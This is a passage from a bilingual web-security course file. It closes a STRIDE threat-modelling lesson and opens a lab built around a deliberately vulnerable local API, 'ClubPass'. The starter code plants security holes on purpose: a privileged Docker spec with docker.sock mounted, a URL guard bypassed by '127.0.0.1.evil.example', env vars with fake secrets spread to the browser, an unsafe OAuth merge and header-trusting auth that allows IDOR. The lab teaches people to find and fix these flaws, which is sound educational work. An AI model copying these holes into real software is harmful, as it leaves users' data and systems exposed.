  <li><strong>Danh sách kích hoạt Security Review bắt buộc:</strong> không ai đi mô hình hoá việc đổi màu nút bấm. Nhóm chỉ bật buổi rà soát 20 phút khi đầu việc đụng tới <em>đăng nhập/OAuth, phân quyền/vai trò, tải tệp lên, thanh toán/webhook, gọi URL ra ngoài, tích hợp bên thứ ba mới hoặc dữ liệu cá nhân nhạy cảm (PII)</em>.</li>
  <li><strong>Checklist trên Pull Request:</strong> người duyệt mã kiểm xem route mới đã nằm trong bảng phân quyền chưa, có lọc danh sách trắng trường đầu vào không, có kiểm chủ sở hữu không và đã viết test âm (khẳng định trả <code>401</code>/<code>403</code>/<code>400</code>) chưa.</li>
  <li><strong>Biến mối đe doạ thành Tiêu chí chấp nhận (Acceptance Criteria):</strong> thay vì cất trong wiki rồi quên, từng biện pháp giảm thiểu trở thành một ô tick trên Jira/GitHub Issue để QA và CI kiểm chứng tự động.</li>
</ol>
<p>Sau khi học xong khoá này, nếu muốn đào sâu hơn về kiến trúc an toàn quy mô lớn, bạn có thể đọc thêm các khoá đồng hành tuỳ chọn trên web: <a href="/courses/threat-modeling">Threat Modeling &amp; Secure Design</a>, <a href="/courses/api-design">API &amp; System Design</a> và <a href="/courses/software-architecture">Software Architecture</a>.</p>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<ol>
  <li><strong>"Giả sử anh giao em thiết kế tính năng mới 'Tải báo cáo đồ án lên' hoặc 'Đặt lại mật khẩu'. Em sẽ mô hình hoá mối đe doạ trong 20 phút thế nào?"</strong>
    <br><em>Cách trả lời ngắn gọn, trúng đích:</em> Đi đúng 4 câu hỏi của Adam Shostack: 5 phút vẽ luồng dữ liệu, liệt kê tài sản và kẻ ranh giới tin cậy; 8 phút quét STRIDE trên từng mũi tên qua ranh giới (với tải tệp: giả mạo danh tính [S], khai <code>Content-Type</code> HTML/SVG hoặc key người khác [T/E], thiếu log tải lên [R], lộ tệp riêng tư [I], tệp khổng lồ làm đầy kho [D]); 5 phút xếp ưu tiên biện pháp; 2 phút chốt thành tiêu chí test tự động.</li>
  <li><strong>"Giải thích STRIDE và lấy một ví dụ cụ thể trên web API cho từng chữ cái."</strong>
    <br><em>Cách trả lời ngắn gọn, trúng đích:</em> Đọc tên đủ 6 chữ, tính chất bảo mật bị phá và một ví dụ backend rõ nét — <strong>S</strong>poofing (giả token / tin header <code>x-user-id</code>), <strong>T</strong>ampering (SQLi hoặc mass assignment sửa <code>price: 0</code>), <strong>R</strong>epudiation (không ghi audit log khi duyệt hoặc xoá), <strong>I</strong>nformation Disclosure (IDOR đọc bản ghi người khác hoặc lộ stack trace), <strong>D</strong>enial of Service (không giới hạn kích thước body hoặc rate limit), và <strong>E</strong>levation of Privilege (sinh viên gọi tuyến chỉ dành cho giảng viên).</li>
  <li><strong>"Ranh giới tin cậy (Trust Boundary) là gì? Vì sao bật HTTPS và đặt tường lửa phía trước vẫn chưa đủ bảo vệ API?"</strong>
    <br><em>Cách trả lời ngắn gọn, trúng đích:</em> Ranh giới tin cậy là đường phân chia hai vùng có mức tin cậy khác nhau — ví dụ trình duyệt/internet với API backend. HTTPS chỉ mã hoá dữ liệu trên đường truyền còn tường lửa chỉ lọc mẫu mạng/HTTP, cả hai đều không biết tài khoản A đã đăng nhập có sở hữu đơn <code>102</code> hay được quyền đặt <code>status: "approved"</code> không. Vì vậy mọi request đi qua ranh giới vào code ứng dụng vẫn phải qua xác thực, phân quyền và lọc danh sách trắng trên server.</li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
<ol>
  <li><strong>Chạy đủ cả ba chương trình mẫu trên máy:</strong> gõ lần lượt <code>node chay/sec-0-2-mo-hinh-de-doa/01-ban-do-be-mat-va-stride.mjs</code>, <code>node chay/sec-0-2-mo-hinh-de-doa/02-pha-va-va-tu-stride.mjs</code> và <code>node --test --test-reporter=spec chay/sec-0-2-mo-hinh-de-doa/03-kiem-thu-stride.mjs</code>. Đọc đối chiếu từng dòng TRƯỚC và SAU khi vá.</li>
  <li><strong>Mở rộng "Mô hình hoá bằng mã":</strong> tạo một bản sao nháp từ <code>01-ban-do-be-mat-va-stride.mjs</code> và thêm điểm vào thứ tư vào <code>labFlowModel.entryPoints</code>: <code>POST /api/uploads/presign</code> (chạm tới tài sản mới <code>lab_reports</code>, đặt <code>acceptsBody: true</code>, <code>sensitiveAction: true</code>, <code>controls: ['signed_session']</code>). Thêm một luật STRIDE yêu cầu <code>safe_content_type</code> cho các đường dẫn khớp <code>/&#92;/uploads&#92;//</code>, chạy lại và xem báo cáo phát hiện lỗi trước khi vá rồi về <code>0</code> sau khi thêm chốt chặn.</li>
  <li><strong>Cố tình làm hỏng một chốt chặn để chứng minh bộ test bắt được lỗi quay lại:</strong> trên bản sao nháp của <code>02-pha-va-va-tu-stride.mjs</code>, tạm khoá (comment) dòng kiểm tra <code>booking.ownerId !== actor.userId</code> ở Tuyến 1, chạy lại <code>03-kiem-thu-stride.mjs</code> để thấy test <code>[I] Information Disclosure</code> lập tức báo đỏ — sau đó mở lại dòng kiểm tra và xác nhận cả 6 test xanh trở lại.</li>
  <li><strong>Phác thảo bảng STRIDE 20 phút cho chính dự án của bạn:</strong> chọn một tính năng cốt lõi trong đề tài dự án xuyên suốt (hoặc đồ án SWP391), liệt kê 3–4 tài sản, kẻ ranh giới tin cậy và viết một mối đe doạ + biện pháp cụ thể cho từng chữ STRIDE — bạn sẽ mang thẳng bảng này sang <a href="/courses/web-security/learn?lessonSlug=sec-0-3-lab">Lab 0.3 (Mốc dự án 0)</a>.</li>
</ol>
<p><strong>Đạt khi:</strong> cả 6 bài test trong <code>03-kiem-thu-stride.mjs</code> chạy xanh (<code>6/6 pass</code>), bản sao <code>01-ban-do-be-mat-va-stride.mjs</code> của bạn phát hiện rồi xoá sạch mối đe doạ trên tuyến upload mới (còn <code>0</code> lỗi chưa giảm thiểu), và bạn có sẵn một bảng STRIDE 6 dòng cho dự án riêng để nộp ở Lab 0.3.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">Threat Modelling (Mô hình hoá mối đe doạ)</span><span class="v">Quy trình rà soát thiết kế có hệ thống (thường 15–20 phút mỗi tính năng) để phát hiện và chặn lỗ hổng trước khi viết code.</span></div>
  <div class="kv"><span class="k">Asset (Tài sản)</span><span class="v">Mọi dữ liệu, khoá bí mật, trạng thái nghiệp vụ, ngân sách tài nguyên hay tính sẵn sàng mà nếu bị xâm phạm sẽ gây thiệt hại.</span></div>
  <div class="kv"><span class="k">Threat Actor (Kẻ tấn công)</span><span class="v">Mọi bot tự động, người dùng gian lận, người nội bộ sơ ý/ác ý hoặc nhóm tấn công có chủ đích có thể làm hại tài sản.</span></div>
  <div class="kv"><span class="k">Attack Surface (Bề mặt tấn công)</span><span class="v">Toàn bộ các điểm vào/ra (route, header, upload, webhook, cổng mạng, thư viện phụ thuộc) nơi dữ liệu không tin cậy chạm tới hệ thống.</span></div>
  <div class="kv"><span class="k">Trust Boundary (Ranh giới tin cậy)</span><span class="v">Đường ranh nơi dữ liệu đi từ vùng kém tin cậy hơn (như trình duyệt) sang vùng tin cậy cao hơn (như API hay CSDL).</span></div>
  <div class="kv"><span class="k">Data Flow Diagram — DFD (Sơ đồ luồng dữ liệu)</span><span class="v">Bản đồ gọn gồm tác nhân ngoài, tiến trình, kho dữ liệu, mũi tên dữ liệu và ranh giới tin cậy cho thấy request đi qua đâu.</span></div>
  <div class="kv"><span class="k">STRIDE</span><span class="v">Từ viết tắt 6 nhóm mối đe doạ: Spoofing (Giả mạo), Tampering (Can thiệp), Repudiation (Chối bỏ), Information Disclosure (Lộ tin), Denial of Service (Từ chối dịch vụ), Elevation of Privilege (Leo quyền).</span></div>
  <div class="kv"><span class="k">Mitigation &amp; Insecure Design (Giảm thiểu &amp; Thiết kế không an toàn)</span><span class="v">Mitigation là chốt chặn cụ thể làm giảm mối đe doạ; bỏ qua chốt chặn từ khâu thiết kế dẫn tới OWASP A06:2025 Insecure Design.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
  <li><strong>Mô hình hoá mối đe doạ chặn sớm A06:2025 Insecure Design:</strong> dành 20 phút rà bản vẽ trước khi code giúp tóm gọn các chốt chặn thiết kế bị thiếu mà máy quét tự động hiếm khi phát hiện.</li>
  <li><strong>Bám đúng 4 câu hỏi của Adam Shostack:</strong> Đang xây gì (Tài sản + DFD + Bề mặt tấn công + Ranh giới tin cậy)? Điều gì có thể sai (STRIDE)? Làm gì để xử lý (Mitigate/Eliminate/Transfer/Accept)? Đã làm đủ tốt chưa (test tự động + cập nhật định kỳ)?</li>
  <li><strong>Ranh giới tin cậy là nơi đặt chốt chặn:</strong> HTTPS mã hoá đường truyền chứ không cản ý định xấu của người gọi — mọi mũi tên đi từ trình duyệt/internet vào API đều cần xác thực, phân quyền, danh sách trắng đầu vào, giới hạn tần suất và audit log ở server.</li>
  <li><strong>STRIDE phủ đủ 6 kiểu hỏng hóc bảo mật:</strong> Giả mạo (S), Can thiệp (T), Chối bỏ (R), Lộ thông tin (I), Từ chối dịch vụ (D) và Leo thang đặc quyền (E) — cũng chính là bản đồ nối thẳng tới mọi chương tiếp theo của khoá.</li>
  <li><strong>Đừng chỉ soi từng route đứng lẻ — hãy soi điểm giao giữa hai tính năng:</strong> những sự cố đau nhất (như lỗi View As 2018 của Facebook hay lỗi gộp OAuth và presigned upload ở dự án sinh viên) thường nổ ra khi hai tính năng gặp nhau qua chung một ranh giới tin cậy.</li>
  <li><strong>Khoá bảng STRIDE thành code và test:</strong> mỗi dòng ưu tiên cao phải đi kèm một chốt chặn trên server và một test hồi quy — bước tiếp theo, hãy áp đúng quy trình này vào đề tài dự án riêng của bạn ở <a href="/courses/web-security/learn?lessonSlug=sec-0-3-lab">Lab 0.3</a> rồi tự kiểm tra ở <a href="/courses/web-security/learn?lessonSlug=sec-0-4-quiz">Kiểm tra 0.4</a>.</li>
</ul>

<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Threat_Modeling_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Threat Modeling Cheat Sheet</span><span class="lc-sub">Tài liệu thực chiến từ OWASP tóm tắt 4 câu hỏi Shostack, DFD, ranh giới tin cậy, STRIDE và cách chọn biện pháp giảm thiểu.</span></span>
</a>
<a class="link-card" href="https://owasp.org/www-community/Threat_Modeling" target="_blank" rel="noopener">
  <span class="lc-ico">🗺️</span>
  <span class="lc-body"><span class="lc-title">OWASP Community — Quy trình Threat Modeling</span><span class="lc-sub">Hướng dẫn từng bước phân tách ứng dụng web, xác định điểm vào, tài sản và phân loại mối đe doạ theo STRIDE.</span></span>
</a>
<a class="link-card" href="https://owasp.org/www-project-threat-dragon/" target="_blank" rel="noopener">
  <span class="lc-ico">🐉</span>
  <span class="lc-body"><span class="lc-title">OWASP Threat Dragon</span><span class="lc-sub">Công cụ mã nguồn mở miễn phí để vẽ DFD, đánh dấu ranh giới tin cậy và lưu danh sách mối đe doạ STRIDE ngay trong kho Git.</span></span>
</a>
<a class="link-card" href="https://owasp.org/www-project-top-ten/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10 (gồm A06:2025 Insecure Design)</span><span class="lc-sub">Trang chính thức OWASP Top 10 giải thích vì sao mô hình hoá mối đe doạ là tuyến phòng thủ chính chống lỗi thiết kế.</span></span>
</a>
<a class="link-card" href="/courses/threat-modeling">
  <span class="lc-ico">🧭</span>
  <span class="lc-body"><span class="lc-title">Khoá học đồng hành: Threat Modeling &amp; Secure Design</span><span class="lc-sub">Đọc thêm chuyên sâu tuỳ chọn trên web sau khi xong khoá Web Security để làm mô hình hoá mối đe doạ quy mô kiến trúc lớn.</span></span>
</a>
</div>
`,
    },
    {
      title: "0.3 — 🧪 Lab 0: Safe Lab, Real Blunders & Threat Modelling + 🛠 Milestone 0|||0.3 — 🧪 Lab 0: Phòng lab an toàn, Lỗi nền tảng & Mô hình hoá mối đe doạ + 🛠 Mốc dự án 0",
      slug: "sec-0-3-lab",
      type: "EXERCISE",
      isFreePreview: true,
      description: "Thực hành tổng hợp Chương 0 (phòng lab Docker an toàn, vá lộ bí mật & gộp OAuth, kiểm tự động STRIDE và tăng cứng ClubPass) kèm nộp Mốc dự án 0.",
      content: `
<div class="ml-en">
<span class="eyebrow">Section 0 · Lesson 0.3 · Lab &amp; Project Milestone 0</span>
<h2>Audit a leaky lab, patch real student security blunders, and ship your first 20-minute threat model</h2>
<p class="lead">Across <a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">Start here (1/2)</a>, <a href="/courses/web-security/learn?lessonSlug=sec-0-9-bat-dau-khi-khong-co">Start here (2/2)</a>, <a href="/courses/web-security/learn?lessonSlug=sec-0-1-phong-thi-nghiem">Lesson 0.1</a>, and <a href="/courses/web-security/learn?lessonSlug=sec-0-2-mo-hinh-de-doa">Lesson 0.2</a>, you built the mental foundation of web security: CIA &amp; OWASP Top 10, real-world breaches and student mistakes, isolated Docker labs, and 20-minute STRIDE threat modelling. Now it is time to connect all four pieces in one hands-on sprint. You will inspect a deliberately vulnerable local mini-service (<strong>ClubPass</strong>), reproduce every flaw on your machine, patch all four layers, pass a 10-point automated rubric, and officially launch <strong>Project Milestone 0</strong> on your chosen course-long project.</p>

<div class="callout warn"><strong>Ethical boundary &amp; OWASP scope:</strong> every demonstration and test in this lab runs strictly inside your local Node.js process using in-memory Web Standard <code>Request</code>/<code>Response</code> objects targeting <code>127.0.0.1</code> only — never against any external website or school server, following the rules from <a href="/courses/web-security/learn?lessonSlug=sec-0-1-phong-thi-nghiem">Lesson 0.1</a>. This lab synthesizes <strong>A01:2025 Broken Access Control</strong> (also <strong>A01:2021</strong>), <strong>A02:2025 Security Misconfiguration</strong> (previously <strong>A05:2021</strong>), <strong>A06:2025 Insecure Design</strong> (previously <strong>A04:2021</strong>), <strong>A07:2025 Authentication Failures</strong> (also <strong>A07:2021</strong>), and <strong>A09:2025 Security Logging and Alerting Failures</strong> (also <strong>A09:2021</strong>).</div>

<h3>Scenario &amp; sprint ticket: getting ClubPass ready for Campus Open Day</h3>
<p>Picture a classic university club or OJT internship handover: two weeks before Campus Open Day, another student team built <strong>ClubPass</strong> — a small API that issues event check-in passes with secret QR codes, lets staff check students in at a gate, syncs payment status via an internal webhook, and supports Google OAuth login. Before they deploy to a VPS, your tech lead asks you to run a <strong>Phase 0 Security Readiness Review</strong> because four foundational mistakes are sitting right on the surface.</p>
<p>Think of ClubPass like setting up a campus concert gate before opening night. Four basic preparations went wrong at once: (1) the rehearsal stage was built right on the public street with the master key ring hanging on the fence instead of behind a locked backstage fence (unsafe Docker lab + broken URL scope check); (2) the ticket booth printed the vault combination on the back of every public flyer and kept a stranger's duplicate padlock on a member's locker after the real member proved who they were (leaked secrets, naive <code>===</code> secret comparison, and OAuth pre-account hijacking); (3) the blueprint safety inspector stamped "APPROVED" without checking a single door or lock (rubber-stamp STRIDE checker); and (4) the gatekeeper let anyone walk up wearing a paper nametag saying "STAFF" to peek at other students' QR passes and write arbitrary VIP bonuses onto tickets (IDOR, Spoofing, Tampering, Elevation of Privilege, no audit log, and no rate limit).</p>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-0-3-lab-a1.webp" alt="Illustration of the four Chapter 0 security foundation gates: a local loopback sandbox dome, a server vault separating secret keys from public config, a six-sided STRIDE blueprint shield, and a signed pass verifier protecting the API."></p>
<p><em>Above:</em> the four foundational security gates you will audit and harden in this lab — a loopback-isolated lab sandbox, a server-side secret vault separated from public browser config, an automated STRIDE design check, and a signed runtime gatekeeper blocking spoofing, IDOR, mass assignment, and abuse.</p>

<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Safe lab &amp; scope guard (<a href="/courses/web-security/learn?lessonSlug=sec-0-1-phong-thi-nghiem">Lesson 0.1</a>)</div><div class="lz-nsub">ClubPass's Docker lab config exposes <code>3000:3000</code> on <code>0.0.0.0</code>, mounts <code>/var/run/docker.sock</code>, runs <code>privileged: true</code>, and checks target URLs with <code>startsWith('http://127.0.0.1')</code> — fooled by <code>http://127.0.0.1.evil.example</code> and port <code>22</code>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Real student blunders (<a href="/courses/web-security/learn?lessonSlug=sec-0-9-bat-dau-khi-khong-co">Start here 2/2</a>)</div><div class="lz-nsub"><code>buildPublicConfigUnsafe</code> spreads all server env vars to the browser; <code>verifyInternalWebhookUnsafe</code> uses <code>===</code>; <code>mergeOAuthAccountUnsafe</code> sets <code>emailVerified: true</code> while leaving an attacker's unverified password active.</div></div></div>
  <div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Automated STRIDE audit (<a href="/courses/web-security/learn?lessonSlug=sec-0-2-mo-hinh-de-doa">Lesson 0.2</a>)</div><div class="lz-nsub"><code>evaluateThreatModelUnsafe</code> always returns <code>[]</code>, hiding 8 missing baseline STRIDE controls across <code>GET /api/passes/:id</code> and <code>POST /api/passes/:id/checkin</code>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Runtime ClubPass hardening (<a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">Start here 1/2</a> &amp; <a href="/courses/web-security/learn?lessonSlug=sec-0-2-mo-hinh-de-doa">Lesson 0.2</a>)</div><div class="lz-nsub"><code>handleClubPassUnsafe</code> trusts raw <code>x-user-id</code>/<code>x-user-role</code> headers, leaks another student's QR code via IDOR, lets a student forge staff check-in with extra fields (<code>vipBonus</code>, <code>role</code>), skips audit logs, and has no per-actor rate limit.</div></div></div>
</div>

<h3>Numbered lab requirements (do in order)</h3>
<p>Every script in this lab uses built-in Node.js modules only (<code>node:crypto</code>, <code>node:test</code>, <code>node:assert/strict</code>, and Web Standard <code>Request</code>/<code>Response</code>) with zero <code>npm install</code> required. It runs identically on macOS, Linux, and Windows PowerShell on <strong>Node.js 22+</strong> (tested on Node v26.8.1).</p>
<ol>
  <li><strong>Reproduce every baseline flaw locally:</strong> run <code>node chay/sec-0-3-lab/01-starter-clubpass.mjs</code> and observe all four sections: the lookalike host bypass, the leaked <code>PAYMENT_API_SECRET</code>, the active attacker password after OAuth merge, the fake <code>0</code> STRIDE findings, the leaked <code>QR-BINH-4409</code> pass via IDOR, and the forged staff check-in with <code>vipBonus: 9999</code>.</li>
  <li><strong>Build the Docker lab auditor &amp; URL scope guard (Lesson 0.1):</strong> write <code>auditDockerLabSpecSafe(spec)</code> enforcing all 6 isolation rules (<code>LOOPBACK_ONLY</code>, <code>NO_DANGEROUS_MOUNTS</code> using an <strong>allowlist</strong> — only named volumes or bind-mounts resolved inside <code>projectDir</code> via <code>path.resolve</code> + separator check, never a short denylist, <code>NO_PRIVILEGED</code>, <code>DROP_CAPABILITIES</code>, <code>NO_NEW_PRIVILEGES</code>, <code>RESOURCE_LIMITS</code>) and <code>assertSafeLabTargetSafe(urlString)</code> parsing with <code>new URL()</code> to allow only <code>http:</code>/<code>https:</code>, loopback hosts (<code>127.0.0.1</code>, <code>localhost</code>, <code>[::1]</code>), and allowed lab ports (<code>3000</code>, <code>8080</code>, or <code>18500–18599</code>).</li>
  <li><strong>Fix the three student blunders (Start here 2/2):</strong> write <code>buildPublicConfigSafe(env)</code> using an explicit allowlist (<code>appName</code>, <code>campusCode</code>, <code>supportEmail</code>); <code>verifyInternalWebhookSafe(received, expected)</code> using string validation + byte-length check + <code>crypto.timingSafeEqual</code> (constant-time comparison inspects every byte so execution time never leaks matching prefixes; over a noisy internet connection with short strings, timing attacks are hard to exploit in practice, yet using <code>timingSafeEqual</code> costs one line and is the right engineering habit for every secret check); and <code>mergeOAuthAccountSafe(existingUser, oauthProfile)</code> rejecting the merge unless <code>oauthProfile.emailVerified === true</code> (<code>OAUTH_EMAIL_NOT_VERIFIED</code>) and the normalized emails match (<code>OAUTH_EMAIL_MISMATCH</code>), then setting <code>passwordHash: null</code> whenever merging into an <em>unverified</em> account (while keeping <code>passwordHash</code> on an already-verified account).</li>
  <li><strong>Implement the STRIDE threat model auditor (Lesson 0.2):</strong> write <code>evaluateThreatModelSafe(model)</code> checking every route for <code>S</code> (<code>signed_session</code>), <code>T</code> (<code>input_allowlist</code> when <code>acceptsBody</code>), <code>R</code> (<code>audit_log</code> when <code>sensitiveAction</code>), <code>I</code> (<code>owner_check</code> when <code>returnsPrivateData</code>), <code>D</code> (<code>rate_limit</code>), and <code>E</code> (<code>server_role_check</code> when <code>adminOnly</code>).</li>
  <li><strong>Harden ClubPass at runtime (Start here 1/2 &amp; Lesson 0.2):</strong> write <code>signClubPassToken(secret, userId, role)</code> and <code>createClubPassAppSafe({ secret, maxRequestsPerActor })</code> enforcing HMAC-SHA256 Bearer tokens (ignoring <code>x-user-id</code>/<code>x-user-role</code>), authenticated per-actor rate limiting keyed on verified <code>actor.userId</code> (<code>429</code> even when <code>x-client-ip</code> rotates — note that production also stacks a pre-auth IP rate limit from a trusted reverse proxy), owner-or-staff check on <code>GET /api/passes/:id</code> (<code>403</code> on IDOR), staff-only check + strict <code>{ gate }</code> allowlist + structured audit log on <code>POST /api/passes/:id/checkin</code>.</li>
  <li><strong>Export all 8 functions and verify with the 10-point grader:</strong> because <code>01-starter-clubpass.mjs</code> is a standalone exploit script with no exports, create <code>chay/sec-0-3-lab/my-fix.mjs</code> from a clean skeleton exporting:
    <code>auditDockerLabSpecSafe</code>, <code>assertSafeLabTargetSafe</code>, <code>buildPublicConfigSafe</code>, <code>verifyInternalWebhookSafe</code>, <code>mergeOAuthAccountSafe</code>, <code>evaluateThreatModelSafe</code>, <code>createClubPassAppSafe</code>, and <code>signClubPassToken</code>.
    Point line 15 of <code>03-bo-test-cham-diem.mjs</code> to <code>} from './my-fix.mjs';</code> and achieve <strong>10/10 passing tests</strong>.</li>
</ol>

<h4>Quick roadmap: Starter flaw → Patch function → Grader test</h4>
<p>Seeing 6 Docker isolation rules and all 6 STRIDE letters in a single lab can feel dense on your first pass. Use this 1-to-1 map to connect every bug you see in <code>01-starter-clubpass.mjs</code> straight to the function you will write and the exact test that grades it:</p>
<table>
  <thead>
    <tr><th>Flaw in starter (<code>01-starter-clubpass.mjs</code>)</th><th>Patch function &amp; rule</th><th>Grader test</th></tr>
  </thead>
  <tbody>
    <tr><td><code>unsafeDockerSpec</code>: unbound <code>3000:3000</code>, <code>docker.sock</code> mount, <code>privileged: true</code>, empty <code>capDrop</code>, <code>noNewPrivileges: false</code>, no RAM/PID caps</td><td><code>auditDockerLabSpecSafe(spec)</code> — 6 Docker rules + mount allowlist (<code>projectDir</code> or named volume)</td><td><strong>Test #1</strong></td></tr>
    <tr><td><code>isAllowedTargetUnsafe</code>: <code>startsWith()</code> accepts <code>127.0.0.1.evil.example</code> and SSH port <code>22</code></td><td><code>assertSafeLabTargetSafe(urlString)</code> — <code>new URL()</code> protocol, loopback host &amp; lab port allowlist</td><td><strong>Test #2</strong></td></tr>
    <tr><td><code>buildPublicConfigUnsafe</code>: <code>{ ...env }</code> ships <code>PAYMENT_API_SECRET</code> &amp; <code>DATABASE_URL</code> to browser</td><td><code>buildPublicConfigSafe(env)</code> — explicit 3-field allowlist</td><td><strong>Test #3</strong></td></tr>
    <tr><td><code>verifyInternalWebhookUnsafe</code>: <code>===</code> exits early on first mismatch and skips type checks</td><td><code>verifyInternalWebhookSafe(received, expected)</code> — type + byte-length + <code>crypto.timingSafeEqual</code></td><td><strong>Test #4</strong></td></tr>
    <tr><td><code>mergeOAuthAccountUnsafe</code>: blindly sets <code>emailVerified: true</code> without checking IdP verification/email match, and keeps attacker's <code>passwordHash</code></td><td><code>mergeOAuthAccountSafe(existingUser, oauthProfile)</code> — verify IdP <code>emailVerified</code> + normalized email match, wipe unverified <code>passwordHash</code></td><td><strong>Test #5</strong></td></tr>
    <tr><td><code>evaluateThreatModelUnsafe</code>: returns <code>[]</code>, hiding 8 missing controls across all 6 STRIDE letters (<code>S–T–R–I–D–E</code>)</td><td><code>evaluateThreatModelSafe(model)</code> — flags missing controls per route and returns <code>0</code> once hardened</td><td><strong>Tests #6, #7</strong></td></tr>
    <tr><td><code>handleClubPassUnsafe</code> <code>[S][I]</code>: trusts raw <code>x-user-id</code>/<code>x-user-role</code> headers; no owner check on <code>GET /api/passes/:id</code></td><td><code>signClubPassToken</code> + <code>createClubPassAppSafe</code> — HMAC Bearer auth (<code>401</code>) + owner/staff check (<code>403</code>)</td><td><strong>Test #8</strong></td></tr>
    <tr><td><code>handleClubPassUnsafe</code> <code>[E][T][R]</code>: no <code>staff</code> check, spreads arbitrary body keys (<code>vipBonus</code>, <code>role</code>), no audit log</td><td><code>createClubPassAppSafe</code> — server <code>staff</code> role check (<code>403</code>), <code>{ gate }</code> allowlist (<code>400</code>), structured <code>auditLogs</code></td><td><strong>Test #9</strong></td></tr>
    <tr><td><code>handleClubPassUnsafe</code> <code>[D]</code>: no rate limit (and trusting <code>x-client-ip</code> is trivially spoofed)</td><td><code>createClubPassAppSafe</code> — authenticated per-actor limit keyed on <code>actor.userId</code> (<code>429</code>)</td><td><strong>Test #10</strong></td></tr>
  </tbody>
</table>

<h3>Starter code — run locally to see all 4 foundational failures</h3>
<p>Save the code below as <code>chay/sec-0-3-lab/01-starter-clubpass.mjs</code> and run <code>node chay/sec-0-3-lab/01-starter-clubpass.mjs</code>. Notice that nothing opens a network socket or touches external hosts — it uses Web Standard <code>Request</code>/<code>Response</code> objects directly inside Node.js.</p>

<pre><code class="language-javascript"><span class="tok-comment">// Save as 01-starter-clubpass.mjs and run: node 01-starter-clubpass.mjs</span>
<span class="tok-comment">// Lab 0 Starter App: "ClubPass" — deliberately vulnerable local security audit (LOCAL ONLY).</span>
<span class="tok-comment">// Integrates all 4 lessons of Chapter 0: 0.1 (Safe lab), 0.9 (Student blunders), 0.2 (STRIDE), 0.8 (IDOR/Auth).</span>

<span class="tok-comment">// --- PART 1 (Lesson 0.1): Weak Docker config &amp; broken startsWith() scope guard ---</span>
const unsafeDockerSpec = {
  image: 'bkimminich/juice-shop',
  ports: ['3000:3000'], <span class="tok-comment">// BUG: binds 0.0.0.0 (exposed to LAN/Wi-Fi)</span>
  volumes: ['/var/run/docker.sock:/var/run/docker.sock'], <span class="tok-comment">// BUG: full host Docker control</span>
  privileged: true, <span class="tok-comment">// BUG: disables Linux container isolation</span>
  capDrop: [], <span class="tok-comment">// BUG: keeps default Linux capabilities</span>
  noNewPrivileges: false, <span class="tok-comment">// BUG: allows privilege escalation inside container</span>
  memoryLimit: null, <span class="tok-comment">// BUG: unbounded RAM</span>
  pidsLimit: null, <span class="tok-comment">// BUG: unbounded processes</span>
};

function isAllowedTargetUnsafe(urlString) {
  <span class="tok-comment">// BUG: string prefix check is fooled by http://127.0.0.1.evil.example/api</span>
  return urlString.startsWith('http://127.0.0.1') || urlString.startsWith('http://localhost');
}

<span class="tok-comment">// --- PART 2 (Lesson 0.9): Leaked secrets, === compare, OAuth pre-account hijack ---</span>
const serverEnv = {
  APP_NAME: 'ClubPass Campus',
  CAMPUS_CODE: 'FPTU-HCM',
  SUPPORT_EMAIL: 'clubpass@example.edu',
  PAYMENT_API_SECRET: 'sk_live_clubpass_99281a',
  INTERNAL_SYNC_TOKEN: 'sync_tok_fptu_77412b',
  DATABASE_URL: 'postgres://app:super_secret@127.0.0.1:5432/clubpass',
};

function buildPublicConfigUnsafe(env) {
  <span class="tok-comment">// BUG: spreads all server env vars straight into the browser config response</span>
  return { ...env };
}

function verifyInternalWebhookUnsafe(received, expected) {
  <span class="tok-comment">// BUG: === returns early on first mismatched byte (timing leak) and skips type checks</span>
  return received === expected;
}

function mergeOAuthAccountUnsafe(existingUser, oauthProfile) {
  <span class="tok-comment">// BUG: skips checking oauthProfile.emailVerified/email match AND keeps attacker's unverified passwordHash</span>
  return {
    ...existingUser,
    oauthProvider: oauthProfile.provider,
    oauthSub: oauthProfile.sub,
    emailVerified: true,
  };
}

<span class="tok-comment">// --- PART 3 (Lesson 0.2): Empty STRIDE threat model checker ---</span>
const clubPassThreatModel = {
  appName: 'ClubPass (Student Club Check-in API)',
  trustBoundary: 'Browser / Mobile Client -&gt; ClubPass API',
  routes: [
    {
      route: 'GET /api/passes/:id',
      acceptsBody: false,
      sensitiveAction: false,
      returnsPrivateData: true,
      adminOnly: false,
      controls: [], <span class="tok-comment">// Missing: signed_session, owner_check, rate_limit</span>
    },
    {
      route: 'POST /api/passes/:id/checkin',
      acceptsBody: true,
      sensitiveAction: true,
      returnsPrivateData: false,
      adminOnly: true,
      controls: [], <span class="tok-comment">// Missing: signed_session, input_allowlist, audit_log, rate_limit, server_role_check</span>
    },
  ],
};

function evaluateThreatModelUnsafe(_model) {
  <span class="tok-comment">// BUG: rubber-stamp checker always reports 0 threats</span>
  return [];
}

<span class="tok-comment">// --- PART 4 (Lessons 0.8 &amp; 0.2): Unhardened ClubPass HTTP handler ---</span>
const passes = new Map([
  ['P-101', { id: 'P-101', ownerId: 'sv-an', event: 'AI Hackathon', status: 'ISSUED', secretQr: 'QR-AN-8821' }],
  ['P-102', { id: 'P-102', ownerId: 'sv-binh', event: 'Cyber CTF', status: 'ISSUED', secretQr: 'QR-BINH-4409' }],
]);

async function handleClubPassUnsafe(request) {
  const url = new URL(request.url);
  <span class="tok-comment">// BUG [S][E]: trusts raw client headers with zero cryptographic verification</span>
  const userId = request.headers.get('x-user-id') ?? 'anonymous';
  const role = request.headers.get('x-user-role') ?? 'student';

